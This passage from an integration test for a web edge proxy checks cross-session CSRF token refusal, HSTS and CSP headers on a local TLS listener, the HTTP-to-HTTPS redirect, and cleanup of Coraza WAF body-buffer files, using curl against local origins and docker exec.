      'Two independent cookies must yield independent CSRF secrets',
    );
    // And a token minted for one jar must not verify for the other: the
    // cross-user check at the edge seam.
    observe(
      'isolation',
      'foreign-csrf-token-refused',
      403,
      status([
        '-b',
        secondJar,
        '-H',
        `Origin: ${origin}`,
        '-H',
        `X-CSRF-Token: ${firstSession}`,
        '-H',
        'Content-Type: application/json',
        '--data',
        '{}',
        `${origin}/api/local-probe/echo`,
      ]),
    );

    // ---------------------------------------------------------------------
    // TLS/HSTS readiness on the local CA listener, and the redirect listener.
    // ---------------------------------------------------------------------
    const tls = headers([
      '-k',
      '--resolve',
      `localhost:${edgePorts.tls}:127.0.0.1`,
      `${tlsOrigin}/`,
    ]);
    assert.equal(
      values(tls, 'strict-transport-security')[0],
      'max-age=31536000',
      'HSTS is emitted by the TLS listener',
    );
    assert.equal(
      values(tls, 'content-security-policy').length,
      1,
      'The TLS listener must not duplicate the document CSP',
    );
    const redirect = run('curl', [
      '--silent',
      '--show-error',
      '--output',
      '/dev/null',
      '--write-out',
      '%{http_code} %{redirect_url}',
      `${redirectOrigin}/some/path`,
    ]).trim();
    assert.match(
      redirect,
      /^308 https:\/\/.+\/some\/path$/,
      'The cleartext listener only redirects to HTTPS',
    );

    // ---------------------------------------------------------------------
    // No Coraza body-buffer spill survives a completed probe.
    // ---------------------------------------------------------------------
    const spills = run('docker', [
      'exec',
      edgeContainer,
      'sh',
      '-c',
      'find /tmp -name "crz*" -print',
    ]);
    assert.equal(
      spills.trim(),
      '',
      'No Coraza request-body buffer may survive a completed probe',
    );

    return {
      observations: observationsSoFar(),
      measuredUploadBytes: measured,
      uploadOverheadBytes: overhead,
      directBindings: directBypassFindings(),
      edgeImage: edgeImageId(),
      edgeImageName: edgeImage,
      payloadDigests: Object.fromEntries(
        Object.entries(payloadPaths).map(([name, path]) => [
          name,
          createHash('sha256').update(readFileSync(path)).digest('hex'),
        ]),
      ),
    };
  } finally {
    await pool.end();
  }
}
